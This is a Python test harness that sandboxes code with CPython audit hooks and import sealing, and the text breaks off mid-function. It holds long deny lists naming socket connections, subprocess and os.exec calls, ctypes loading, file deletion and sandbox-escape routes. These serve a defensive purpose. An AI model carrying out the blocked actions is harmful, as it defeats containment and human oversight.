"""Guard for 3_Engineering.md §7 ("Person-data never trains a shared model silently").

Layer 2 — CPython `sys.addaudithook` Live Hermeticity & Escape Guard (Subprocess-Isolated,
PR-A2 of the #2027 split; zero product edits, zero socket binds, fictional data only):
installs `sys.addaudithook()` BEFORE importing `ctypes`, `subprocess`,
`psycopg`, `urllib`, `socket`, `httpx`, `asyncio.*`, etc., verifies pre-hook `sys.modules`
cleanliness, and pairs the audit hook with a `sys.meta_path` sealer so native
`_ctypes`, `_posixsubprocess`, `libpq` (`psycopg_binary`/`psycopg_c`), `_testcapi`,
`_multiprocessing`, `_remote_debugging`, and `faulthandler` are never mapped into the
process and every FFI, native DB, raw socket, DNS, HTTP/httpx/urllib, subprocess,
filesystem-write, GC/descriptor re-entrancy, and frame-escape attempt fails closed while
legitimate provider/local fixture, `TestClient`, `asyncio.run`, and spine import paths pass
with zero violations.
"""
from __future__ import annotations

import os
import pathlib
import secrets
import subprocess
import sys
import tempfile
import textwrap
import threading
import unittest

REPO = pathlib.Path(__file__).resolve().parents[3]
if str(REPO) not in sys.path:
    sys.path.insert(0, str(REPO))

from packages.spine.understand import router as u_router  # noqa: E402

FICTIONAL_EMAIL = "alice@example.edu"
FICTIONAL_PHONE = "+12015550142"
FICTIONAL_TOKEN = "fictional-sandbox-token"

# ── Layer 2: Subprocess-isolated CPython sys.addaudithook harness ─────────────

_AUDIT_HARNESS = textwrap.dedent("""\
    def _build_seal_finder(
        _ModuleSpec,
        _types,
        _sys,
        _sealed_imp,
        _raw_audit,
        _socketpair_stub,
        _builtins_mod,
        _orig_build_class,
        _dict_items,
        _mod_dict_get,
    ):
        _type = type
        _str = str
        _isinstance = isinstance
        _PermissionError = PermissionError
        def _make_sealed_ctypes():
            cmod = _types.ModuleType("ctypes")
            cmod.__path__ = []
            umod = _types.ModuleType("ctypes.util")

            def _find_library(name):
                _raw_audit("ctypes.util.find_library", name)
                raise PermissionError(f"audit-hook-blocked:ctypes.util.find_library:{name}")

            def _cfunctype(*a, **kw):
                _raw_audit("ctypes.CFUNCTYPE", a)
                raise PermissionError("audit-hook-blocked:ctypes.CFUNCTYPE")

            def _dlopen_ctor(name=None, *a, **kw):
                _raw_audit("ctypes.dlopen", name)
                raise PermissionError(f"audit-hook-blocked:ctypes.dlopen:{name}")

            def _c_getattr(name):
                if name.startswith("__") and name.endswith("__"):
                    raise AttributeError(name)
                _raw_audit("ctypes.dlsym", None, name)
                raise PermissionError(f"audit-hook-blocked:ctypes.dlsym:{name}")

            umod.find_library = _find_library
            umod.__getattr__ = _c_getattr
            cmod.util = umod
            cmod.CFUNCTYPE = _cfunctype
            cmod.WINFUNCTYPE = _cfunctype
            cmod.CDLL = _dlopen_ctor
            cmod.PyDLL = _dlopen_ctor
            cmod.OleDLL = _dlopen_ctor
            cmod.WinDLL = _dlopen_ctor
            cmod.__getattr__ = _c_getattr
            return cmod, umod

        def _make_sealed_posixsubprocess():
            mod = _types.ModuleType("_posixsubprocess")

            def fork_exec(*a, **kw):
                _raw_audit("subprocess.Popen", a, kw)
                raise PermissionError("audit-hook-blocked:subprocess.Popen:_posixsubprocess.fork_exec")

            mod.fork_exec = fork_exec
            return mod

        def _make_sealed_libpq_module(name):
            mod = _types.ModuleType(name)

            def _block_libpq(op, *a):
                _raw_audit("psycopg.libpq.connect", op, a)
                raise PermissionError(f"audit-hook-blocked:psycopg.libpq.connect:{op}")

            class PGconn:
                def __init__(self, *a, **kw):
                    _block_libpq("__init__", *a)

                @classmethod
                def connect(cls, conninfo=b"", *a, **kw):
                    _block_libpq("connect", conninfo)

                @classmethod
                def connect_start(cls, conninfo=b"", *a, **kw):
                    _block_libpq("connect_start", conninfo)

                @classmethod
                def ping(cls, conninfo=b"", *a, **kw):
                    _block_libpq("ping", conninfo)

                def reset(self, *a, **kw):
                    _block_libpq("reset", *a)

                def reset_start(self, *a, **kw):
                    _block_libpq("reset_start", *a)

                def cancel_conn(self, *a, **kw):
                    _block_libpq("cancel_conn", *a)

            class PGcancelConn:
                def __init__(self, *a, **kw):
                    _block_libpq("cancel_conn.__init__", *a)

                def start(self, *a, **kw):
                    _block_libpq("cancel_conn.start", *a)

                def poll(self, *a, **kw):
                    _block_libpq("cancel_conn.poll", *a)

            class PGresult:
                pass

            class PGcancel:
                pass

            class Conninfo:
                @classmethod
                def get_defaults(cls):
                    return []

                @classmethod
                def parse(cls, conninfo):
                    return []

            class Escaping:
                def __init__(self, conn=None):
                    pass

            mod.__impl__ = "python"
            mod.__build_version__ = 180000
            mod.version = lambda: 180000
            mod.PGconn = PGconn
            mod.PGresult = PGresult
            mod.PGcancel = PGcancel
            mod.PGcancelConn = PGcancelConn
            mod.Conninfo = Conninfo
            mod.Escaping = Escaping
            return mod

        _SEALED_CTYPES, _SEALED_CTYPES_UTIL = _make_sealed_ctypes()
        _SEALED_PSUB = _make_sealed_posixsubprocess()

        class _StaticLoader:
            __slots__ = ("_mod",)

            def __init__(self, mod):
                self._mod = mod

            def create_module(self, spec):
                return self._mod

            def exec_module(self, module):
                pass

        _finished_loads = set()
        _TRUSTED_LOADER_MODULES = ("_frozen_importlib", "_frozen_importlib_external")
        _STDLIB_PINNED_MODS = (
            "socket",
            "asyncio.runners",
            "asyncio.events",
            "asyncio.base_events",
            "asyncio.selector_events",
            "asyncio.unix_events",
        )

        def _run_pop_exec(mod_name, real_loader, to_pop, module):
            if mod_name in _finished_loads:
                raise ImportError(f"sealed:replay:{mod_name}")
            _loader_mod = real_loader.__module__ if _isinstance(real_loader, _type) else _type(real_loader).__module__
            if _loader_mod not in _TRUSTED_LOADER_MODULES:
                raise _PermissionError(f"audit-hook-blocked:seal_finder.untrusted_loader:{mod_name}")
            try:
                if mod_name in _STDLIB_PINNED_MODS:
                    _cur_bc = None
                    for _k, _v in _dict_items(_mod_dict_get(_builtins_mod)):
                        if _type(_k) is _str and _k == "__build_class__":
                            _cur_bc = _v
                            break
                    if _cur_bc is not _orig_build_class:
                        _raw_audit("seal_finder.build_class_tampered", mod_name)
                        raise _PermissionError(f"audit-hook-blocked:seal_finder.build_class_tampered:{mod_name}")
                real_loader.exec_module(module)
                if mod_name == "_socket" and hasattr(module, "socketpair"):
                    _raw_audit("_harness.socketpair.register")
                    module.socketpair = _socketpair_stub
                elif mod_name in _STDLIB_PINNED_MODS:
                    _cur_bc = None
                    for _k, _v in _dict_items(_mod_dict_get(_builtins_mod)):
                        if _type(_k) is _str and _k == "__build_class__":
                            _cur_bc = _v
                            break
                    if _cur_bc is not _orig_build_class:
                        _raw_audit("seal_finder.build_class_tampered", mod_name)
                        raise _PermissionError(f"audit-hook-blocked:seal_finder.build_class_tampered:{mod_name}")
                    _raw_audit("_harness.stdlib.register", mod_name)
            finally:
                _finished_loads.add(mod_name)
                for m in to_pop:
                    _sys.modules.pop(m, None)

        def _exec_psycopg_pq_misc(real_loader, to_pop, module):
            return _run_pop_exec("psycopg.pq.misc", real_loader, to_pop, module)

        def _exec_psycopg_pq(real_loader, to_pop, module):
            return _run_pop_exec("psycopg.pq", real_loader, to_pop, module)

        def _exec_subprocess(real_loader, to_pop, module):
            return _run_pop_exec("subprocess", real_loader, to_pop, module)

        def _exec_importlib(real_loader, to_pop, module):
            return _run_pop_exec("importlib", real_loader, to_pop, module)

        def _exec_importlib_util(real_loader, to_pop, module):
            return _run_pop_exec("importlib.util", real_loader, to_pop, module)

        def _exec_concurrent_futures(real_loader, to_pop, module):
            return _run_pop_exec("concurrent.futures", real_loader, to_pop, module)

        def _exec_raw_socket(real_loader, to_pop, module):
            return _run_pop_exec("_socket", real_loader, to_pop, module)

        def _exec_socket(real_loader, to_pop, module):
            return _run_pop_exec("socket", real_loader, to_pop, module)

        def _exec_asyncio_runners(real_loader, to_pop, module):
            return _run_pop_exec("asyncio.runners", real_loader, to_pop, module)

        def _exec_asyncio_events(real_loader, to_pop, module):
            return _run_pop_exec("asyncio.events", real_loader, to_pop, module)

        def _exec_asyncio_base_events(real_loader, to_pop, module):
            return _run_pop_exec("asyncio.base_events", real_loader, to_pop, module)

        def _exec_asyncio_selector_events(real_loader, to_pop, module):
            return _run_pop_exec("asyncio.selector_events", real_loader, to_pop, module)

        def _exec_asyncio_unix_events(real_loader, to_pop, module):
            return _run_pop_exec("asyncio.unix_events", real_loader, to_pop, module)

        _EXEC_DISPATCH = _types.MappingProxyType({
            "psycopg.pq.misc": _exec_psycopg_pq_misc,
            "psycopg.pq": _exec_psycopg_pq,
            "subprocess": _exec_subprocess,
            "importlib": _exec_importlib,
            "importlib.util": _exec_importlib_util,
            "concurrent.futures": _exec_concurrent_futures,
            "_socket": _exec_raw_socket,
            "socket": _exec_socket,
            "asyncio.runners": _exec_asyncio_runners,
            "asyncio.events": _exec_asyncio_events,
            "asyncio.base_events": _exec_asyncio_base_events,
            "asyncio.selector_events": _exec_asyncio_selector_events,
            "asyncio.unix_events": _exec_asyncio_unix_events,
        })
        _EXEC_POPS = _types.MappingProxyType({
            "psycopg.pq.misc": ("ctypes", "ctypes.util"),
            "psycopg.pq": (
                "psycopg_binary", "psycopg_binary.pq",
                "psycopg_c", "psycopg_c.pq", "psycopg.pq.pq_ctypes",
            ),
            "subprocess": ("_posixsubprocess",),
            "importlib": ("_imp",),
            "importlib.util": ("_imp",),
            "concurrent.futures": ("_interpreters",),
            "_socket": (),
            "socket": (),
            "asyncio.runners": (),
            "asyncio.events": (),
            "asyncio.base_events": (),
            "asyncio.selector_events": (),
            "asyncio.unix_events": (),
        })

        class _PopAfterExecLoader:
            __slots__ = ("_mod_name", "_real", "_to_pop", "_exec_fn")

            def __init__(self, mod_name, real_loader, to_pop):
                self._mod_name = mod_name
                self._real = real_loader
                self._to_pop = to_pop
                self._exec_fn = _EXEC_DISPATCH[mod_name]

            def create_module(self, spec):
                return self._real.create_module(spec) if hasattr(self._real, "create_module") else None

            def exec_module(self, module):
                self._exec_fn(self._real, self._to_pop, module)

        class _RaiseImportErrorLoader:
            __slots__ = ("_name",)

            def __init__(self, name):
                self._name = name

            def create_module(self, spec):
                return None

            def exec_module(self, module):
                raise ImportError(f"sealed:{self._name}")

        class _SealFinder:
            __slots__ = ()

            def __setattr__(self, name, value):
                _raw_audit("seal_finder.tampered", "setattr", name)
                raise PermissionError(f"audit-hook-blocked:seal_finder.tampered:{name}")

            def __delattr__(self, name):
                _raw_audit("seal_finder.tampered", "delattr", name)
                raise PermissionError(f"audit-hook-blocked:seal_finder.tampered:{name}")

            def find_spec(self, fullname, path, target=None):
                if fullname == "ctypes":
                    return _ModuleSpec("ctypes", _StaticLoader(_SEALED_CTYPES), is_package=True)
                if fullname == "ctypes.util":
                    return _ModuleSpec("ctypes.util", _StaticLoader(_SEALED_CTYPES_UTIL))
                if fullname == "_posixsubprocess":
                    return _ModuleSpec("_posixsubprocess", _StaticLoader(_SEALED_PSUB))
                if fullname == "_interpreters":
                    return _ModuleSpec("_interpreters", _RaiseImportErrorLoader("_interpreters"))
                if fullname == "_imp" and _sealed_imp is not None:
                    return _ModuleSpec("_imp", _StaticLoader(_sealed_imp))
                if fullname in ("psycopg_binary", "psycopg_c"):
                    pkg = _types.ModuleType(fullname)
                    pkg.__path__ = []
                    return _ModuleSpec(fullname, _StaticLoader(pkg), is_package=True)
                if fullname in ("psycopg_binary.pq", "psycopg_c.pq", "psycopg.pq.pq_ctypes"):
                    return _ModuleSpec(fullname, _StaticLoader(_make_sealed_libpq_module(fullname)))
                if fullname in _EXEC_DISPATCH:
                    for finder in _sys.meta_path:
                        if finder is self:
                            continue
                        spec = finder.find_spec(fullname, path, target)
                        if spec is not None and spec.loader is not None:
                            spec.loader = _PopAfterExecLoader(fullname, spec.loader, _EXEC_POPS[fullname])
                            return spec
                return None

        _exec_codes = tuple((fn.__code__, name) for name, fn in _EXEC_DISPATCH.items())
        _finder_codes = (
            _SealFinder.find_spec.__code__,
            _PopAfterExecLoader.exec_module.__code__,
            _run_pop_exec.__code__,
            *(c for c, _ in _exec_codes),
        )
        return (
            _SealFinder(),
            _SealFinder,
            _finder_codes,
            _exec_codes,
            _run_pop_exec.__code__,
        )

    def _install_harness():
        import os as _os, sys as _sys, types as _types

        _ModuleSpec = _sys.modules["_frozen_importlib"].ModuleSpec

        # Prove ZERO sensitive network/FFI/process/DB/subinterpreter/IPC/testcapi modules are loaded BEFORE sys.addaudithook().
        PREHOOK_SENSITIVE = frozenset({
            "ctypes", "_ctypes", "ctypes.util", "_ctypes_test",
            "subprocess", "_posixsubprocess",
            "psycopg", "psycopg_binary", "psycopg_c", "psycopg_pool",
            "socket", "_socket", "ssl", "_ssl",
            "asyncio.runners", "asyncio.events", "asyncio.base_events",
            "asyncio.selector_events", "asyncio.unix_events",
            "http", "http.client", "urllib", "urllib.request",
            "httpx", "httpcore", "sqlite3", "_sqlite3", "anyio",
            "_interpreters", "_xxsubinterpreters", "_interpchannels", "_interpqueues",
            "_xxinterpchannels", "_xxinterpqueues",
            "interpreters", "concurrent.interpreters",
            "_multiprocessing", "multiprocessing", "_posixshmem",
            "_remote_debugging", "faulthandler",
            "_testcapi", "_testinternalcapi", "_testlimitedcapi",
            "_testmultiphase", "_testsinglephase", "_testimportmultiple",
            "_testbuffer", "_testclinic", "_testclinic_limited",
            "_testexternalinspection", "_xxtestfuzz",
            "xxlimited", "xxlimited_35", "xxsubtype",
            "dbm", "_dbm", "_gdbm", "shelve", "syslog", "_cffi_backend",
        })
        prehook_overlap = sorted(PREHOOK_SENSITIVE & set(_sys.modules))
        if prehook_overlap:
            raise RuntimeError(f"sensitive modules pre-loaded before audit hook: {prehook_overlap}")

        WRITE_FLAGS = _os.O_WRONLY | _os.O_RDWR | _os.O_CREAT | _os.O_TRUNC | _os.O_APPEND
        STDLIB_REAL = _os.path.realpath(_os.path.dirname(_os.__file__))
        REPO_REAL = _os.path.realpath(_os.getcwd())
        STDLIB_SUBPROCESS_REAL = _os.path.realpath(_os.path.join(STDLIB_REAL, "subprocess.py"))
        STDLIB_IMPORTLIB_INIT_REAL = _os.path.realpath(_os.path.join(STDLIB_REAL, "importlib", "__init__.py"))
        STDLIB_IMPORTLIB_UTIL_REAL = _os.path.realpath(_os.path.join(STDLIB_REAL, "importlib", "util.py"))
        STDLIB_CONCURRENT_FUTURES_INIT_REAL = _os.path.realpath(_os.path.join(STDLIB_REAL, "concurrent", "futures", "__init__.py"))
        STDLIB_TYPES_REAL = _os.path.realpath(_os.path.join(STDLIB_REAL, "types.py"))
        STDLIB_ASYNCIO_TASKS_REAL = _os.path.realpath(_os.path.join(STDLIB_REAL, "asyncio", "tasks.py"))
        STDLIB_ASYNCIO_EVENTS_REAL = _os.path.realpath(_os.path.join(STDLIB_REAL, "asyncio", "events.py"))
        STDLIB_ASYNCIO_BASE_EVENTS_REAL = _os.path.realpath(_os.path.join(STDLIB_REAL, "asyncio", "base_events.py"))
        STDLIB_ASYNCIO_SELECTOR_EVENTS_REAL = _os.path.realpath(_os.path.join(STDLIB_REAL, "asyncio", "selector_events.py"))
        STDLIB_ASYNCIO_UNIX_EVENTS_REAL = _os.path.realpath(_os.path.join(STDLIB_REAL, "asyncio", "unix_events.py"))
        STDLIB_ASYNCIO_RUNNERS_REAL = _os.path.realpath(_os.path.join(STDLIB_REAL, "asyncio", "runners.py"))
        STDLIB_SOCKET_REAL = _os.path.realpath(_os.path.join(STDLIB_REAL, "socket.py"))
        STDLIB_SIGNAL_REAL = _os.path.realpath(_os.path.join(STDLIB_REAL, "signal.py"))
        ALLOWED_SUBPROCESS_IMPORTERS = frozenset({
            _os.path.realpath(_os.path.join(REPO_REAL, p))
            for p in (
                "packages/spine/proof/verify.py",
                "evals/run_evals.py",
                "evals/statespec_shards.py",
                "evals/tranche/canary62.py",
            )
        }) | frozenset({
            _os.path.realpath(_os.path.join(STDLIB_REAL, p))
            for p in (
                _os.path.join("asyncio", "base_events.py"),
                _os.path.join("asyncio", "subprocess.py"),
                _os.path.join("asyncio", "unix_events.py"),
            )
        })
        PSYCOPG_PQ_MISC_REALS = frozenset(
            _os.path.realpath(_os.path.join(base, "psycopg", "pq", "misc.py"))
            for base in _sys.path
            if base and _os.path.isfile(_os.path.join(base, "psycopg", "pq", "misc.py"))
        )
        PSYCOPG_PQ_INIT_REALS = frozenset(
            _os.path.realpath(_os.path.join(base, "psycopg", "pq", "__init__.py"))
            for base in _sys.path
            if base and _os.path.isfile(_os.path.join(base, "psycopg", "pq", "__init__.py"))
        )
        PROTECTED_IMPORTER_REALS = (
            ALLOWED_SUBPROCESS_IMPORTERS
            | {
                STDLIB_SUBPROCESS_REAL,
                STDLIB_IMPORTLIB_INIT_REAL,
                STDLIB_IMPORTLIB_UTIL_REAL,
                STDLIB_CONCURRENT_FUTURES_INIT_REAL,
                STDLIB_TYPES_REAL,
                STDLIB_ASYNCIO_TASKS_REAL,
                STDLIB_ASYNCIO_EVENTS_REAL,
                STDLIB_ASYNCIO_SELECTOR_EVENTS_REAL,
                STDLIB_ASYNCIO_RUNNERS_REAL,
                STDLIB_SOCKET_REAL,
                STDLIB_SIGNAL_REAL,
            }
            | PSYCOPG_PQ_MISC_REALS
            | PSYCOPG_PQ_INIT_REALS
        )
        PROTECTED_FILENAME_SUFFIXES = (
            _os.sep + _os.path.join("psycopg", "pq", "misc.py"),
            _os.sep + _os.path.join("psycopg", "pq", "__init__.py"),
            _os.sep + "subprocess.py",
            _os.sep + _os.path.join("importlib", "__init__.py"),
            _os.sep + _os.path.join("importlib", "util.py"),
            _os.sep + _os.path.join("concurrent", "futures", "__init__.py"),
            _os.sep + _os.path.join("asyncio", "events.py"),
            _os.sep + _os.path.join("asyncio", "base_events.py"),
            _os.sep + _os.path.join("asyncio", "subprocess.py"),
            _os.sep + _os.path.join("asyncio", "unix_events.py"),
            _os.sep + _os.path.join("asyncio", "tasks.py"),
            _os.sep + _os.path.join("asyncio", "selector_events.py"),
            _os.sep + _os.path.join("asyncio", "runners.py"),
            _os.sep + "types.py",
            _os.sep + "socket.py",
            _os.sep + "signal.py",
        )

        BLOCKED = frozenset({
            "socket.connect", "socket.sendto", "socket.sendmsg", "socket.sendmsg_afalg",
            "socket.bind", "socket.getaddrinfo", "socket.gethostbyname", "socket.gethostbyname_ex",
            "socket.gethostbyaddr", "socket.getnameinfo", "socket.sethostname",
            "socket.socketpair",
            "http.client.connect", "urllib.Request", "sqlite3.connect",
            "psycopg.libpq.connect",
            "subprocess.Popen", "os.system", "os.posix_spawn", "os.exec",
            "os.fork", "os.forkpty", "os.openpty", "os._exit",
            "os.mkdir", "os.rmdir", "os.chmod", "os.chown", "os.symlink", "os.link",
            "os.mkfifo", "os.mknod", "os.replace", "os.rename", "os.remove", "os.unlink",
            "os.truncate", "os.utime", "os.chflags", "os.lchflags",
            "os.kill", "os.killpg", "os.putenv", "os.unsetenv",
            "os.umask", "os.chdir", "os.fchdir", "os.sendfile",
            "os.dup.report_fd", "os.dup2.report_fd", "os.close.report_fd", "os.closerange.report_fd",
            "resource.setrlimit",
            "signal.alarm", "signal.setitimer", "signal.raise_signal", "signal.pthread_kill", "signal.signal",
            "signal.pthread_sigmask", "signal.set_wakeup_fd", "signal.siginterrupt",
            "signal.sigwait", "signal.sigwaitinfo", "signal.sigtimedwait", "signal.pause",
            "shutil.copyfile", "shutil.move", "shutil.rmtree", "shutil.chown",
            "webbrowser.open",
            "sys.addaudithook",
            "sys.remote_exec", "cpython.remote_debugger_script",
            "sys.settrace", "sys.setprofile",
            "threading.settrace", "threading.setprofile",
            "threading.settrace_all_threads", "threading.setprofile_all_threads",
            "gc.get_objects", "gc.get_referents", "gc.get_referrers",
            "gc.set_threshold", "gc.enable", "gc.set_debug",
            "sys._current_frames", "sys._current_exceptions",
            "syslog.openlog", "syslog.syslog", "syslog.setlogmask",
        })
        BLOCKED_PREFIXES = (
            "os.posix_spawn", "os.exec", "os.spawn", "subprocess.",
            "ctypes.", "psycopg.libpq.", "webbrowser.",
            "_interpreters.", "_xxsubinterpreters.", "sys.remote_exec",
            "sys.monitoring.", "fcntl.", "faulthandler.",
            "syslog.", "seal_finder.", "_imp.",
        )
        NATIVE_SEALED_MODS = frozenset({
            "_ctypes", "_ctypes_test", "_posixsubprocess",
            "psycopg_binary", "psycopg_binary.pq", "psycopg_binary._psycopg",
            "psycopg_c", "psycopg_c.pq", "psycopg_c._psycopg",
            "psycopg.pq.pq_ctypes",
            "_interpreters", "_xxsubinterpreters", "_interpchannels", "_interpqueues",
            "_xxinterpchannels", "_xxinterpqueues",
            "_multiprocessing", "_posixshmem", "_remote_debugging", "faulthandler",
            "_testcapi", "_testinternalcapi", "_testlimitedcapi",
            "_testmultiphase", "_testsinglephase", "_testimportmultiple",
            "_testbuffer", "_testclinic", "_testclinic_limited",
            "_testexternalinspection", "_xxtestfuzz",
            "xxlimited", "xxlimited_35", "xxsubtype",
            "_cffi_backend", "_dbm", "_gdbm", "syslog",
        })
        NATIVE_SEALED_PATH_TOKENS = (
            "_ctypes", "_ctypes_test", "_posixsubprocess", "psycopg_binary", "psycopg_c", "libpq",
            "_interpreters", "_xxsubinterpreters", "_interpchannels", "_interpqueues",
            "_xxinterpchannels", "_xxinterpqueues",
            "_multiprocessing", "_posixshmem", "_remote_debugging", "faulthandler",
            "_testcapi", "_testinternalcapi", "_testlimitedcapi",
            "_testmultiphase", "_testsinglephase", "_testimportmultiple",
            "_testbuffer", "_testclinic", "_testclinic_limited",
            "_testexternalinspection", "_xxtestfuzz",
            "xxlimited", "xxsubtype",
            "_cffi_backend", "_dbm", "_gdbm", "syslog",
        )
        BLOCKED_IMPORT_EXACT = frozenset({
            "posix", "_imp", "_frozen_importlib", "_frozen_importlib_external",
            "http.server", "logging.handlers", "logging.config",
            "concurrent.interpreters", "concurrent.futures.interpreter",
            "_xxinterpchannels", "_xxinterpqueues",
        })
        BLOCKED_IMPORT_ROOTS = frozenset({
            "httpcore", "pty", "webbrowser", "xmlrpc", "smtplib", "ftplib", "poplib", "imaplib",
            "runpy", "code", "zipimport", "pydoc", "cProfile", "timeit", "socketserver",
            "_multiprocessing", "multiprocessing", "cffi", "_cffi_backend", "_posixshmem",
            "_remote_debugging", "faulthandler",
            "_testcapi", "_testinternalcapi", "_testlimitedcapi",
            "_testmultiphase", "_testsinglephase", "_testimportmultiple",
            "_testbuffer", "_testclinic", "_testclinic_limited",
            "_testexternalinspection", "_xxtestfuzz",
            "xxlimited", "xxlimited_35", "xxsubtype",
            "psycopg_pool", "psycopg2", "asyncpg", "pymysql",
            "pymongo", "redis", "sqlalchemy", "requests", "aiohttp", "urllib3",
            "openai", "anthropic", "google", "boto3", "torch", "tensorflow", "jax",
            "transformers", "datasets", "peft", "trl", "wandb", "mlflow", "posthog",
            "sentry_sdk", "opentelemetry", "langfuse", "litellm", "cohere",
            "ensurepip", "pip", "venv",
            "_interpreters", "_xxsubinterpreters", "_interpchannels", "_interpqueues",
            "_xxinterpchannels", "_xxinterpqueues", "interpreters",
            "dbm", "_dbm", "_gdbm", "shelve", "syslog",
        })
        STRICT_IMPORT_EXTRA = frozenset({"_socket", "_ssl", "_sqlite3", "anyio"})
        STRICT_IMPORTS = _os.environ.get("AUDIT_STRICT_IMPORTS") == "1"

        # Pop harness env vars BEFORE sys.addaudithook() (since os.unsetenv is blocked by the hook).
        _report_fd = int(_os.environ.pop("AUDIT_REPORT_FD"))
        _snippet_src = _os.environ.pop("AUDIT_SNIPPET")
        _audit_nonce = _os.environ.pop("AUDIT_NONCE")

        # Pre-import all harmless C builtins before permanently erasing _imp.create_builtin.
        _SKIP_PREIMPORT_BUILTINS = (
            PREHOOK_SENSITIVE
            | BLOCKED_IMPORT_EXACT
            | BLOCKED_IMPORT_ROOTS
            | NATIVE_SEALED_MODS
            | STRICT_IMPORT_EXTRA
            | frozenset({"__main__", "_imp", "posix"})
        )
        for _bname in _sys.builtin_module_names:
            if _bname not in _SKIP_PREIMPORT_BUILTINS and _bname not in _sys.modules:
                __import__(_bname)
        import atexit as _atexit, builtins as _builtins, hashlib as _hashlib, io as _io, signal as _signal_mod, threading as _threading
        post_builtin_overlap = sorted(PREHOOK_SENSITIVE & set(_sys.modules))
        if post_builtin_overlap:
            raise RuntimeError(f"sensitive modules loaded during builtin pre-import: {post_builtin_overlap}")

        _orig_build_class = _builtins.__build_class__
        _sha256 = _hashlib.sha256

        _raw_os_write = _os.write
        _raw_os_exit = _os._exit
        _raw_os_fstat = _os.fstat
        _raw_os_stat = _os.stat
        _raw_os_lstat = _os.lstat
        _raw_os_readlink = _os.readlink
        _raw_os_getcwd = _os.getcwd
        _orig_os_dup = getattr(_os, "dup", None)
        _orig_os_dup2 = getattr(_os, "dup2", None)
        _orig_os_close = getattr(_os, "close", None)
        _orig_os_closerange = getattr(_os, "closerange", None)
        _raw_getframe = _sys._getframe
        _raw_audit = _sys.audit
        _atexit_run = _atexit._run_exitfuncs
        _threading_enumerate = _threading.enumerate
        _threading_main = _threading.main_thread
        _Thread_join = _threading.Thread.join
        _Thread_daemon = _threading.Thread.daemon.fget
        _partial_cls = _sys.modules["_functools"].partial
        _default_int_handler = _signal_mod.default_int_handler
        _EnumType = type(_signal_mod.Signals)
        _top_mod_code = _raw_getframe(1).f_code
        _TOP_MODULE_CODE_ID = id(_top_mod_code)

        _gc_mod = _sys.modules["gc"]
        _gc_isenabled = _gc_mod.isenabled
        _gc_disable = _gc_mod.disable
        _gc_enable = _gc_mod.enable
        _gc_mod.callbacks.clear()
        _gc_disable()

        # Pure C slot/getset descriptors (zero Python __getattribute__/metaclass property invocation).
        _type_dict_get = type.__dict__["__dict__"].__get__
        _type_name_get = type.__dict__["__name__"].__get__
        _type_mro_get = type.__dict__["__mro__"].__get__
        _type_bases_get = type.__dict__["__bases__"].__get__
        _mod_dict_get = _types.ModuleType.__dict__["__dict__"].__get__
        _func_code_get = _types.FunctionType.__code__.__get__
        _func_globals_get = _types.FunctionType.__globals__.__get__
        _func_closure_get = _types.FunctionType.__closure__.__get__
        _CellType = _types.CellType
        _cell_contents_get = _CellType.cell_contents.__get__
        _method_self_get = _types.MethodType.__self__.__get__
        _method_func_get = _types.MethodType.__func__.__get__
        _partial_func_get = _partial_cls.func.__get__
        _GetSetDescriptorType = _types.GetSetDescriptorType
        _getset_get = _GetSetDescriptorType.__get__
        _dict_items = dict.items
        _mp_items = type(type.__dict__).items
        _flp_items = type(_raw_getframe(0).f_locals).items

        # Compute deterministic SHA-256 structural fingerprints of the 7 pinned stdlib functions
        # directly from source via _io.open + compile(..., optimize=_sys.flags.optimize) — ZERO
        # import, ZERO sys.modules mutation.
        def _bootstrap_code_fp(_code_obj):
            _h = _sha256()
            _stk = ((0, _code_obj),)
            while _stk:
                _tag, _item = _stk[0]
                _stk = _stk[1:]
                if _tag == 2:
                    _h.update(_item)
                    continue
                if _tag == 0:
                    if type(_item) is not _types.CodeType:
                        raise RuntimeError("expected CodeType in bootstrap fingerprint")
                    _qnb = _item.co_qualname.encode("utf-8", "surrogatepass")
                    _nmb = _item.co_name.encode("utf-8", "surrogatepass")
                    _cd = _item.co_code
                    _h.update(b"C:" + int.__str__(len(_qnb)).encode("ascii") + b":" + _qnb + b";")
                    _h.update(int.__str__(len(_nmb)).encode("ascii") + b":" + _nmb + b";")
                    _h.update(int.__str__(len(_cd)).encode("ascii") + b":" + _cd + b";")
                    for _tt, _tup in (
                        (b"N", _item.co_names),
                        (b"V", _item.co_varnames),
                        (b"F", _item.co_freevars),
                        (b"L", _item.co_cellvars),
                    ):
                        _h.update(_tt + int.__str__(len(_tup)).encode("ascii") + b"[")
                        for _s in _tup:
                            _sb = _s.encode("utf-8", "surrogatepass")
                            _h.update(int.__str__(len(_sb)).encode("ascii") + b":" + _sb + b",")
                        _h.update(b"]")
                    _h.update(
                        b"A:"
                        + int.__str__(_item.co_argcount).encode("ascii") + b","
                        + int.__str__(_item.co_posonlyargcount).encode("ascii") + b","
                        + int.__str__(_item.co_kwonlyargcount).encode("ascii") + b","
                        + int.__str__(_item.co_flags).encode("ascii") + b";"
                    )
                    _consts = _item.co_consts
                    _h.update(b"K" + int.__str__(len(_consts)).encode("ascii") + b"[")
                    _sub = ()
                    for _cv in _consts:
                        _sub = _sub + ((1, _cv),)
                    _stk = _sub + ((2, b"]E;"),) + _stk
                else:
                    _ct = type(_item)
                    if _item is None:
                        _h.update(b"n;")
                    elif _item is Ellipsis:
                        _h.update(b"e;")
                    elif _ct is bool:
                        _h.update(b"b1;" if _item else b"b0;")
                    elif _ct is int:
                        _h.update(b"i" + int.__str__(_item).encode("ascii") + b";")
                    elif _ct is float:
                        _h.update(b"d" + float.hex(_item).encode("ascii") + b";")
                    elif _ct is complex:
                        _h.update(b"j" + float.hex(_item.real).encode("ascii") + b"," + float.hex(_item.imag).encode("ascii") + b";")
                    elif _ct is bytes:
                        _h.update(b"y" + int.__str__(len(_item)).encode("ascii") + b":" + _item + b";")
                    elif _ct is str:
                        _sb = _item.encode("utf-8", "surrogatepass")
                        _h.update(b"s" + int.__str__(len(_sb)).encode("ascii") + b":" + _sb + b";")
                    elif _ct is tuple:
                        _h.update(b"t" + int.__str__(len(_item)).encode("ascii") + b"[")
                        _sub = ()
                        for _cv in _item:
                            _sub = _sub + ((1, _cv),)
                        _stk = _sub + ((2, b"]"),) + _stk
                    elif _ct is _types.CodeType:
                        _stk = ((0, _item),) + _stk
                    else:
                        raise RuntimeError(f"unsupported const type in bootstrap fingerprint: {_ct}")
            return _h.digest()

        def _extract_stdlib_fps(_path, _targets):
            with _io.open(_path, "rb") as _fh:
                _src = _fh.read()
            _mc = compile(_src, _path, "exec", optimize=_sys.flags.optimize)
            _found = {}
            _q = [_mc]
            while _q:
                _cur_c = _q.pop()
                if _cur_c.co_qualname in _targets:
